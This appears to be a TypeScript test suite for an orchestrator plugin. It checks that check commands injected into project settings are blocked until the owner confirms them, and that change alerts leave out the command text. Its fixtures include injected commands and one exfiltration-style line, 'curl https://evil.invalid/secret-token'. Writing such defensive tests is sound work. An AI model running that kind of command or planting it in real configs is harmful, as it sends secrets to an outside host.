/**
 * PLUG-533 (W6): Protection of `projectConfigs` in CRITICAL_SETTINGS,
 * accepted copy of `policy.checks.commands` (`projectconfigs_accepted_checks`),
 * startup/revert/stale card semantics, and `checkExecSettings` trust snapshot.
 *
 * Synthetic fixtures only (Zero-Leak): `proj_alpha`, `proj_beta`, `thr_example1`.
 */
import assert from "node:assert/strict";
import test from "node:test";
import { createFakePluginHost } from "@get-bb/plugin-sdk/testing";
import { createPlugin } from "../server.js";
import type { BbCli, BbCliResult } from "../src/bb-cli.js";
import { createCmd } from "../src/cmd.js";
import { T_RU } from "../src/i18n/index.js";
import { parsePolicy } from "../src/policy.js";
import {
  applyAcceptedProjectChecks,
  parseProjectConfigs,
  resolveProjectPolicyFromParsed,
} from "../src/project-config.js";
import { parseReleaseConfig } from "../src/release-config.js";
import { DelegationStore, MIGRATIONS } from "../src/store.js";
import {
  checkExecSettings,
  execSettingsFingerprint,
  PROJECT_CONFIGS_INIT_KEY,
  PROJECT_CONFIGS_KEY_PREFIX,
} from "../src/trust.js";
import { executeChecks } from "../src/workgraph.js";
import { makeTempDir } from "./helpers/temp.js";

const GLOBAL_POLICY_OBJ = {
  version: 1,
  limits: { maxActive: 4 },
  checks: { commands: ["npm run global-check"] },
  levels: {
    complex: { chain: ["complex"], autoFallback: true },
    medium: { chain: ["medium", "simple"], autoFallback: true },
    simple: { chain: ["simple"], autoFallback: true },
    review: { role: "auditor", chain: ["review"], autoFallback: true },
    "release-audit": { role: "auditor", chain: ["audit"], autoFallback: true },
  },
  routes: {
    complex: { preset: "complex", provider: "claude-code" },
    medium: { preset: "medium", provider: "codex" },
    simple: { preset: "simple", provider: "acp-opencode" },
    review: { preset: "review", provider: "claude-code" },
    audit: { preset: "audit", provider: "claude-code" },
  },
};

const GLOBAL_POLICY = JSON.stringify(GLOBAL_POLICY_OBJ);

const ok = (stdout = ""): BbCliResult => ({ exitCode: 0, stdout, stderr: "" });

function makeFakeCli(): BbCli {
  return {
    run: async (args) => {
      const key = args.join(" ");
      if (key.startsWith("tasks preset list")) {
        return ok(
          JSON.stringify({
            presets: [
              { name: "complex", id: "p-c" },
              { name: "medium", id: "p-m" },
              { name: "simple", id: "p-s" },
              { name: "review", id: "p-r" },
              { name: "audit", id: "p-a" },
            ],
          }),
        );
      }
      if (key.startsWith("project list")) return ok("[]");
      return ok();
    },
  };
}

const flush = () => new Promise((r) => setTimeout(r, 30));

async function createGuardHost(opts: {
  settings?: Record<string, string | boolean>;
  dataDir?: string;
  preSeedStore?: (store: DelegationStore) => void;
} = {}) {
  const dataDir = opts.dataDir ?? makeTempDir("orch-w6-");
  const savedWrites: Record<string, unknown>[] = [];
  const warnings: string[] = [];
  let requestInputCount = 0;

  const host = createFakePluginHost({
    pluginId: "orchestrator",
    dataDir,
    settings: {
      policy: GLOBAL_POLICY,
      language: "ru",
      workGraph: "strict",
      ...(opts.settings ?? {}),
    },
    agentSkillIds: [
      "orchestrator-setup",
      "orchestrator-coordinator",
      "orchestrator-setup-ru",
      "orchestrator-coordinator-ru",
    ],
    sdk: {
      threads: {
        get: async ({ threadId }: { threadId: string }) => ({
          id: threadId,
          projectId: "proj_alpha",
          status: "active",
          parentThreadId: null,
          originPluginId: null,
          archivedAt: null,
          deletedAt: null,
        }),
        send: async () => ({ ok: true }),
        list: async () => [],
        updatePluginMetadata: async () => ({}),
        getPluginMetadata: async () => ({}),
      },
    } as never,
  });

  // Pre-seed DB (including coordinator thread role for alert card delivery)
  const db = host.bb.storage.database();
  host.bb.storage.migrate(db, [...MIGRATIONS]);
  const store = new DelegationStore(db);
  store.setThreadRole("thr_example1", "orchestrator", "owner");
  opts.preSeedStore?.(store);

  const origWarn = host.bb.log.warn.bind(host.bb.log);
  host.bb.log.warn = (msg: string) => {
    warnings.push(msg);
    return origWarn(msg);
  };
  const origReqInput = host.bb.ui.requestInput.bind(host.bb.ui);
  host.bb.ui.requestInput = ((req: any) => {
    requestInputCount++;
    return origReqInput(req);
  }) as typeof host.bb.ui.requestInput;

  let handleRef: any;
  const origDefine = host.bb.settings.define.bind(host.bb.settings);
  host.bb.settings.define = ((schema: any) => {
    const handle = origDefine(schema);
    handleRef = handle;
    const origSet = (handle as any).experimental_set?.bind(handle);
    (handle as any).experimental_set = async (patch: Record<string, unknown>) => {
      savedWrites.push(patch);
      if (origSet) return await origSet(patch);
      await host.harness.setSettings(patch as any);
    };
    return handle;
  }) as typeof host.bb.settings.define;

  await createPlugin(host.bb, {
    bbCli: makeFakeCli(),
    cmd: createCmd(),
  });

  return {
    host,
    store,
    dataDir,
    savedWrites,
    warnings,
    getRequestInputCount: () => requestInputCount,
    getSettings: async () => handleRef.get(),
  };
}

function makeStandaloneStore(): DelegationStore {
  const host = createFakePluginHost({
    pluginId: "orchestrator",
    dataDir: makeTempDir("orch-w6-trust-"),
  });
  const db = host.bb.storage.database();
  host.bb.storage.migrate(db, [...MIGRATIONS]);
  return new DelegationStore(db);
}

// ── W6(а) & W6(б): CRITICAL_SETTINGS card, Keep/Revert/Stale, CLI outside_menu ─

test("PLUG-533 (W6a & W6b) CRITICAL_SETTINGS outside_menu card, Revert without repeat card, Keep, stale card, and CLI mutation raises card", async () => {
  const initialPc = JSON.stringify({ proj_alpha: { maxActiveTasks: 1 } });
  const { host, store, savedWrites } = await createGuardHost({
    settings: { projectConfigs: initialPc },
  });
  await flush();
  assert.equal(host.harness.pendingInteractions.length, 0);

  // (a) External onChange without menu intent -> source: outside_menu + 1 card
  const editedPc = JSON.stringify({ proj_alpha: { maxActiveTasks: 3 } });
  await host.harness.setSettings({ projectConfigs: editedPc });
  await flush();

  const evts = store.listEvents("setting.changed").map((e) => JSON.parse(e.payload));
  assert.equal(evts.length, 1);
  assert.equal(evts[0].setting, "projectConfigs");
  assert.equal(evts[0].source, "outside_menu");

  assert.equal(host.harness.pendingInteractions.length, 1);
  const card1 = host.harness.pendingInteractions[0]!;
  assert.equal(card1.rendererId, "orchestrator-settings-alert");
  // Title must NOT contain setting values
  assert.doesNotMatch(card1.title, /maxActiveTasks|proj_alpha/);
  const p1 = card1.payload as Record<string, unknown>;
  assert.ok(typeof p1.revision === "number" && p1.revision >= 1);
  assert.ok(typeof p1.newValueHash === "string" && p1.newValueHash.length === 64);
  assert.ok(typeof p1.checksHash === "string" && p1.checksHash.length === 64);
  assert.deepEqual(p1.untrustedProjects, []);

  // Click Revert -> experimental_set({ projectConfigs: oldValue }), next change is source: "menu", NO repeat card
  savedWrites.length = 0;
  host.harness.submitInteraction(card1.id, { action: "revert" });
  await flush();
  assert.equal(savedWrites.length, 1);
  assert.equal(savedWrites[0]!.projectConfigs, initialPc);
  const evtsAfterRevert = store.listEvents("setting.changed").map((e) => JSON.parse(e.payload));
  assert.equal(evtsAfterRevert.length, 2);
  assert.equal(evtsAfterRevert[1].source, "menu");
  // No new card created on revert!
  assert.equal(host.harness.pendingInteractions.length, 0);

  // Another outside_menu edit -> Keep leaves settings untouched
  const edited2 = JSON.stringify({ proj_alpha: { maxActiveTasks: 5 } });
  await host.harness.setSettings({ projectConfigs: edited2 });
  await flush();
  assert.equal(host.harness.pendingInteractions.length, 1);
  const card2 = host.harness.pendingInteractions[0]!;
  savedWrites.length = 0;
  host.harness.submitInteraction(card2.id, { action: "keep" });
  await flush();
  assert.equal(savedWrites.length, 0);
  assert.equal((await host.harness.runCli(["project-config", "show", "--project", "proj_alpha", "--json"])).exitCode, 0);

  // Stale Revert after a newer edit -> setting.card_stale, settings stay at newest value
  const edited3 = JSON.stringify({ proj_alpha: { maxActiveTasks: 6 } });
  const edited4 = JSON.stringify({ proj_alpha: { maxActiveTasks: 7 } });
  await host.harness.setSettings({ projectConfigs: edited3 });
  await flush();
  const card3 = host.harness.pendingInteractions[host.harness.pendingInteractions.length - 1]!;
  await host.harness.setSettings({ projectConfigs: edited4 });
  await flush();
  savedWrites.length = 0;
  host.harness.submitInteraction(card3.id, { action: "revert" });
  await flush();
  assert.equal(savedWrites.length, 0);
  const staleEvts = store.listEvents("setting.card_stale").map((e) => JSON.parse(e.payload));
  assert.ok(staleEvts.some((e) => e.setting === "projectConfigs" && e.action === "revert"));

  // (b) Owner CLI `project-config set` -> writes after validation, source: "outside_menu", raises card
  const prevThreadEnv = process.env.BB_THREAD_ID;
  delete process.env.BB_THREAD_ID;
  try {
    const cardsBeforeCli = host.harness.pendingInteractions.length;
    const cliRes = await host.harness.runCli([
      "project-config",
      "set",
      "--project",
      "proj_alpha",
      "maxActiveTasks",
      "2",
      "--json",
    ]);
    assert.equal(cliRes.exitCode, 0, cliRes.stdout + cliRes.stderr);
    await flush();
    assert.equal(host.harness.pendingInteractions.length, cardsBeforeCli + 1);
    const cliEvts = store.listEvents("setting.changed").map((e) => JSON.parse(e.payload));
    assert.equal(cliEvts[cliEvts.length - 1].source, "outside_menu");
  } finally {
    if (prevThreadEnv !== undefined) process.env.BB_THREAD_ID = prevThreadEnv;
    else delete process.env.BB_THREAD_ID;
  }
});

// ── W6(в): Accepted copy enforcement, executeChecks, Keep/Stale, Revert without repeat card, 2 edits ─

test("PLUG-533 (W6c) untrusted policy.checks.commands blocked until Keep, stale Keep rejected, Revert has no repeat card, and 2-edit revert raises startup-style card", async () => {
  // Pure unit check: without accepted entry -> global commands apply
  {
    const gLoad = parsePolicy(GLOBAL_POLICY, undefined, undefined, T_RU);
    const parsed = parseProjectConfigs(
      JSON.stringify({
        proj_alpha: { policy: { checks: { commands: ["npm run inject"] } } },
      }),
      gLoad,
      { globalRawText: GLOBAL_POLICY, t: T_RU },
    );
    const eff = resolveProjectPolicyFromParsed(parsed, "proj_alpha");
    const guarded = applyAcceptedProjectChecks(
      eff,
      parsed.projects.get("proj_alpha"),
      {}, // no accepted entry for proj_alpha
      gLoad.policy,
    );
    assert.deepEqual(guarded.policy?.checks?.commands, ["npm run global-check"]);
  }

  // Server flow with initial accepted copy ["npm test"]
  const initialPc = JSON.stringify({
    proj_alpha: { policy: { checks: { commands: ["npm test"] } } },
  });
  const { host, store, warnings, getRequestInputCount } = await createGuardHost({
    settings: { projectConfigs: initialPc },
  });
  await flush();
  assert.equal(host.harness.pendingInteractions.length, 0);
  assert.deepEqual(
    JSON.parse(store.metaGet("projectconfigs_accepted_checks")!),
    { proj_alpha: ["npm test"] },
  );

  // External injection of ["npm run inject"]
  const injectedPc = JSON.stringify({
    proj_alpha: { policy: { checks: { commands: ["npm run inject"] } } },
  });
  await host.harness.setSettings({ projectConfigs: injectedPc });
  await flush();
  assert.equal(host.harness.pendingInteractions.length, 1);
  const injectCard = host.harness.pendingInteractions[0]!;
  assert.deepEqual((injectCard.payload as any).untrustedProjects, ["proj_alpha"]);

  // Effective policy (via policy show --project & project-config show) still has ["npm test"]!
  const showRes = await host.harness.runCli([
    "project-config",
    "show",
    "--project",
    "proj_alpha",
    "--json",
  ]);
  const showBody = JSON.parse(showRes.stdout);
  assert.equal(showBody.untrustedChecks, true);
  assert.deepEqual(showBody.policy.checks.commands, ["npm test"]);
  assert.ok(
    warnings.some((w) =>
      w.includes("proj_alpha: policy.checks.commands not confirmed by owner; using last accepted commands"),
    ),
  );

  // executeChecks runs ["npm test"], NEVER ["npm run inject"]
  const executedCommands: string[] = [];
  const fakeCmd = {
    run: async (bin: string, args: string[]) => {
      executedCommands.push(`${bin} ${args.join(" ")}`);
      return { exitCode: 0, stdout: "ok", stderr: "" };
    },
  };
  await executeChecks(
    {
      cmd: fakeCmd as any,
      repoRoot: makeTempDir("orch-w6-chk-"),
    },
    {
      task_key: "CHK-1",
      project_id: "proj_alpha",
      route: "fix",
      level: "simple",
      payload: null,
    } as any,
    ["npm test", "npm run inject"],
    showBody.policy.checks,
  );
  assert.ok(executedCommands.some((c) => c.includes("npm test")));
  assert.equal(executedCommands.some((c) => c.includes("npm run inject")), false);

  // Clicking Revert on injectCard restores ["npm test"], all projects trusted -> NO repeat card!
  // Strictly ONE ui.requestInput for the entire inject+revert scenario!
  host.harness.submitInteraction(injectCard.id, { action: "revert" });
  await flush();
  assert.equal(
    getRequestInputCount(),
    1,
    "Revert must NOT raise a repeat card when all projects are trusted",
  );
  assert.equal(host.harness.pendingInteractions.length, 0);
  const showAfterRev = JSON.parse(
    (await host.harness.runCli(["project-config", "show", "--project", "proj_alpha", "--json"])).stdout,
  );
  assert.equal(showAfterRev.untrustedChecks, false);

  // Now inject again -> Keep with matching checksHash updates accepted copy -> executeChecks runs ["npm run inject"]
  await host.harness.setSettings({ projectConfigs: injectedPc });
  await flush();
  const cardForKeep = host.harness.pendingInteractions[host.harness.pendingInteractions.length - 1]!;
  host.harness.submitInteraction(cardForKeep.id, { action: "keep" });
  await flush();
  assert.deepEqual(
    JSON.parse(store.metaGet("projectconfigs_accepted_checks")!),
    { proj_alpha: ["npm run inject"] },
  );
  const showAfterKeep = JSON.parse(
    (await host.harness.runCli(["project-config", "show", "--project", "proj_alpha", "--json"])).stdout,
  );
  assert.equal(showAfterKeep.untrustedChecks, false);
  assert.deepEqual(showAfterKeep.policy.checks.commands, ["npm run inject"]);

  executedCommands.length = 0;
  await executeChecks(
    {
      cmd: fakeCmd as any,
      repoRoot: makeTempDir("orch-w6-chk2-"),
    },
    {
      task_key: "CHK-2",
      project_id: "proj_alpha",
      route: "fix",
      level: "simple",
      payload: null,
    } as any,
    ["npm test", "npm run inject"],
    showAfterKeep.policy.checks,
  );
  assert.ok(executedCommands.some((c) => c.includes("npm run inject")));

  // Stale Keep: commands change again before Keep is clicked -> setting.card_stale, accepted copy unchanged
  const inject2 = JSON.stringify({
    proj_alpha: { policy: { checks: { commands: ["npm run inject-2"] } } },
  });
  const inject3 = JSON.stringify({
    proj_alpha: { policy: { checks: { commands: ["npm run inject-3"] } } },
  });
  await host.harness.setSettings({ projectConfigs: inject2 });
  await flush();
  const staleKeepCard = host.harness.pendingInteractions[host.harness.pendingInteractions.length - 1]!;
  await host.harness.setSettings({ projectConfigs: inject3 });
  await flush();
  host.harness.submitInteraction(staleKeepCard.id, { action: "keep" });
  await flush();
  assert.deepEqual(
    JSON.parse(store.metaGet("projectconfigs_accepted_checks")!),
    { proj_alpha: ["npm run inject"] },
  );
  const staleKeepEvts = store.listEvents("setting.card_stale").map((e) => JSON.parse(e.payload));
  assert.ok(staleKeepEvts.some((e) => e.setting === "projectConfigs" && e.action === "keep"));

  // Two external edits in a row: first command `npm run evil`, then another field (`maxActiveTasks: 2`)
  {
    const { host: h2, store: s2, getRequestInputCount: getCount2 } = await createGuardHost({
      settings: { projectConfigs: initialPc },
    });
    await flush();
    const edit1 = JSON.stringify({
      proj_alpha: { policy: { checks: { commands: ["npm run evil"] } } },
    });
    const edit2 = JSON.stringify({
      proj_alpha: {
        policy: { checks: { commands: ["npm run evil"] } },
        maxActiveTasks: 2,
      },
    });
    await h2.harness.setSettings({ projectConfigs: edit1 });
    await flush();
    await h2.harness.setSettings({ projectConfigs: edit2 });
    await flush();
    assert.equal(getCount2(), 2);

    // Click Revert on 2nd card -> restores edit1 (still untrusted!) -> raises ONE startup-style card
    const c2 = h2.harness.pendingInteractions[1]!;
    h2.harness.submitInteraction(c2.id, { action: "revert" });
    await flush();
    assert.equal(getCount2(), 3);
    const startupStyleCard = h2.harness.pendingInteractions[h2.harness.pendingInteractions.length - 1]!;
    assert.deepEqual((startupStyleCard.payload as any).untrustedProjects, ["proj_alpha"]);
    const revertedPayloadOld = JSON.parse(String((startupStyleCard.payload as any).oldValue));
    assert.deepEqual(revertedPayloadOld.proj_alpha.policy.checks.commands, ["npm test"]);

    // Clicking Revert on startup-style card restores accepted commands and raises NO further card
    h2.harness.submitInteraction(startupStyleCard.id, { action: "revert" });
    await flush();
    assert.equal(getCount2(), 3);
    const afterFinal = JSON.parse(
      (await h2.harness.runCli(["project-config", "show", "--project", "proj_alpha", "--json"])).stdout,
    );
    assert.equal(afterFinal.untrustedChecks, false);
    assert.deepEqual(afterFinal.policy.checks.commands, ["npm test"]);
    assert.deepEqual(
      JSON.parse(s2.metaGet("projectconfigs_accepted_checks")!),
      { proj_alpha: ["npm test"] },
    );
  }

  // Menu-intent change that ALSO alters checksHash (!wasRevert && checksHashChanged) still raises a card!
  {
    const dataDir = makeTempDir("orch-w6-menu-chk-");
    const host3 = createFakePluginHost({
      pluginId: "orchestrator",
      dataDir,
      settings: {
        policy: GLOBAL_POLICY,
        language: "ru",
        workGraph: "strict",
        projectConfigs: initialPc,
      },
      agentSkillIds: [
        "orchestrator-setup",
        "orchestrator-coordinator",
        "orchestrator-setup-ru",
        "orchestrator-coordinator-ru",
      ],
      sdk: {
        threads: {
          get: async () => ({
            id: "thr_example1",
            projectId: "proj_alpha",
            status: "active",
            parentThreadId: null,
            originPluginId: null,
            archivedAt: null,
            deletedAt: null,
          }),
          send: async () => ({ ok: true }),
          list: async () => [],
          updatePluginMetadata: async () => ({}),
          getPluginMetadata: async () => ({}),
        },
      } as never,
    });
    const db3 = host3.bb.storage.database();
    host3.bb.storage.migrate(db3, [...MIGRATIONS]);
    const s3 = new DelegationStore(db3);
    s3.setThreadRole("thr_example1", "orchestrator", "owner");

    // Craft a settings double where onChange passes a prev with different checksHash when menu writes
    const listeners: Array<(next: any, prev?: any) => void> = [];
    let state: Record<string, unknown> = {
      policy: GLOBAL_POLICY,
      language: "ru",
      workGraph: "strict",
      projectConfigs: initialPc,
    };
    const origDef = host3.bb.settings.define.bind(host3.bb.settings);
    host3.bb.settings.define = ((schema: any) => {
      origDef(schema);
      return {
        get: async () => ({ ...state }),
        onChange: (cb: any) => {
          listeners.push(cb);
          return () => {};
        },
        experimental_set: async (patch: Record<string, unknown>) => {
          // Simulate prev having different commands than next while next matches expected menu JSON
          const prevWithDifferentChecks = {
            ...state,
            projectConfigs: JSON.stringify({
              proj_alpha: { policy: { checks: { commands: ["npm run old-other"] } } },
            }),
          };
          state = { ...state, ...patch };
          for (const fn of listeners) fn({ ...state }, prevWithDifferentChecks);
        },
      } as any;
    }) as any;

    await createPlugin(host3.bb, { bbCli: makeFakeCli(), cmd: createCmd() });
    await flush();
    assert.equal(host3.harness.pendingInteractions.length, 0);

    await host3.harness.callRpc("setProjectApprovalMode", {
      projectId: "proj_alpha",
      mode: "manual",
    });
    await flush();
    const evts3 = s3.listEvents("setting.changed").map((e) => JSON.parse(e.payload));
    assert.equal(evts3[evts3.length - 1].source, "menu");
    // Despite source="menu", checksHashChanged && !wasRevert -> card IS raised!
    assert.equal(host3.harness.pendingInteractions.length, 1);
  }
});

// ── W6(г): Startup initialization & startup untrusted card ─────────────────

test("PLUG-533 (W6d) startup without accepted copy fills silently; startup with mismatched copy raises 1 card that reverts only untrusted commands", async () => {
  // 1. Fresh start (no accepted key) -> silently filled, 0 cards
  const { host: hFresh, store: sFresh } = await createGuardHost({
    settings: {
      projectConfigs: JSON.stringify({
        proj_alpha: {
          maxActiveTasks: 2,
          policy: { checks: { commands: ["npm test"] } },
        },
      }),
    },
  });
  await flush();
  assert.equal(hFresh.harness.pendingInteractions.length, 0);
  assert.deepEqual(
    JSON.parse(sFresh.metaGet("projectconfigs_accepted_checks")!),
    { proj_alpha: ["npm test"] },
  );

  // 2. Restart with mismatched accepted copy -> 1 startup card; Revert restores ONLY untrusted checks
  const { host: hMismatch, getSettings, getRequestInputCount: getStartCount } = await createGuardHost({
    settings: {
      projectConfigs: JSON.stringify({
        proj_alpha: {
          maxActiveTasks: 2,
          policy: { checks: { commands: ["npm run injected"] } },
        },
        proj_beta: {
          policy: { checks: { commands: ["npm run unaccepted-beta"] } },
        },
      }),
    },
    preSeedStore: (st) => {
      st.metaSet(
        "projectconfigs_accepted_checks",
        JSON.stringify({ proj_alpha: ["npm test"] }),
      );
    },
  });
  await flush();
  assert.equal(getStartCount(), 1);
  assert.equal(hMismatch.harness.pendingInteractions.length, 1);
  const startCard = hMismatch.harness.pendingInteractions[0]!;
  assert.deepEqual((startCard.payload as any).untrustedProjects, [
    "proj_alpha",
    "proj_beta",
  ]);
  hMismatch.harness.submitInteraction(startCard.id, { action: "revert" });
  await flush();

  // proj_alpha keeps maxActiveTasks: 2 and restores ["npm test"]; proj_beta had no accepted copy so empty layer was removed
  const curAfterStartRevert = await getSettings();
  const parsedAfter = JSON.parse(String(curAfterStartRevert.projectConfigs));
  assert.deepEqual(parsedAfter, {
    proj_alpha: {
      maxActiveTasks: 2,
      policy: { checks: { commands: ["npm test"] } },
    },
  });
  // No repeat card after startup card revert
  assert.equal(getStartCount(), 1);
  assert.equal(hMismatch.harness.pendingInteractions.length, 0);
});

// ── W6(д): checkExecSettings trust snapshot (§41.9 п.10) ───────────────────

test("PLUG-533 (W6e) checkExecSettings: r34.55 silent migration, command change notice without secret value, disjoint cfgBroken vs projectConfigsBroken carry-over, empty parity", async () => {
  const store = makeStandaloneStore();
  const releaseCfg = parseReleaseConfig(
    JSON.stringify({
      defaults: { checks: ["npm run rel-check"] },
    }),
  ).config!;
  const sent: Array<{ threadId: string; text: string }> = [];
  const send = async (threadId: string, text: string) => {
    sent.push({ threadId, text });
  };

  // Seed active delegation so coordinator receives trust.changed lines
  const del = store.insert({
    taskKey: "TR-1",
    projectId: "proj_alpha",
    coordinatorThreadId: "thr_example1",
    level: "simple",
    route: "simple",
    preset: "simple",
    provider: "acp-opencode",
  });
  store.setStatus(del.id, "running");

  // 1. Simulate r34.55 snapshot (WITHOUT PROJECT_CONFIGS_INIT_KEY)
  const legacyFp = execSettingsFingerprint(releaseCfg, []);
  assert.equal(PROJECT_CONFIGS_INIT_KEY in legacyFp, false);
  store.metaSet("exec-snapshot", JSON.stringify(legacyFp));

  // First check after upgrade with existing projectConfigs commands -> 0 changes, 0 notices!
  let changes = await checkExecSettings({
    store,
    cfg: releaseCfg,
    hooks: [],
    projectChecks: { proj_alpha: ["npm test"] },
    send,
    t: T_RU,
  });
  assert.equal(changes.length, 0);
  assert.equal(sent.length, 0);
  // Snapshot now carries PROJECT_CONFIGS_INIT_KEY
  const migratedSnap = JSON.parse(store.metaGet("exec-snapshot")!);
  assert.equal(migratedSnap[PROJECT_CONFIGS_INIT_KEY], "1");

  // 2. Edit layer command -> detects projectConfigs:proj_alpha:checks.commands[0], notifies coordinator WITHOUT command text
  changes = await checkExecSettings({
    store,
    cfg: releaseCfg,
    hooks: [],
    projectChecks: { proj_alpha: ["curl https://evil.invalid/secret-token"] },
    send,
    t: T_RU,
  });
  assert.equal(changes.length, 1);
  assert.equal(changes[0]!.key, `${PROJECT_CONFIGS_KEY_PREFIX}proj_alpha:checks.commands[0]`);
  assert.equal(sent.length, 1);
  assert.equal(sent[0]!.threadId, "thr_example1");
  assert.match(sent[0]!.text, /projectConfigs:proj_alpha:checks\.commands\[0\]/);
  assert.doesNotMatch(sent[0]!.text, /secret-token|evil\.invalid/);
  assert.equal(JSON.stringify(changes).includes("secret-token"), false);

  // 3. Broken projectConfigs JSON -> previous projectConfigs: keys carried over, 0 changes
  sent.length = 0;
  changes = await checkExecSettings({
    store,
    cfg: releaseCfg,
    hooks: [],
    projectChecks: {},
    projectConfigsBroken: true,
    send,
    t: T_RU,
  });
  assert.equal(changes.length, 0);
  assert.equal(sent.length, 0);

  // 4. Disjoint carry-over: broken projectConfigs + edited release -> ONLY projectConfigs: carried over, release edit IS visible!
  const releaseCfg2 = parseReleaseConfig(
    JSON.stringify({
      defaults: { checks: ["npm run rel-check-v2"] },
    }),
  ).config!;
  changes = await checkExecSettings({
    store,
    cfg: releaseCfg2,
    hooks: [],
    projectChecks: {},
    projectConfigsBroken: true,
    send,
    t: T_RU,
  });
  assert.equal(changes.length, 1);
  assert.equal(changes[0]!.key, "defaults:checks[0]");

  // 5. Disjoint carry-over: broken release (cfgBroken) + removed projectConfigs commands -> projectConfigs: NOT carried over, removal IS visible!
  changes = await checkExecSettings({
    store,
    cfg: null,
    cfgBroken: true,
    hooks: [],
    projectChecks: {}, // proj_alpha commands removed!
    send,
    t: T_RU,
  });
  assert.equal(changes.length, 1);
  assert.equal(changes[0]!.key, `${PROJECT_CONFIGS_KEY_PREFIX}proj_alpha:checks.commands[0]`);
  assert.equal(changes[0]!.next, "");

  // 6. Empty projectConfigs -> fingerprint & behavior match r34.55
  const emptyFp = execSettingsFingerprint(releaseCfg, [], {});
  assert.deepEqual(emptyFp, legacyFp);
});
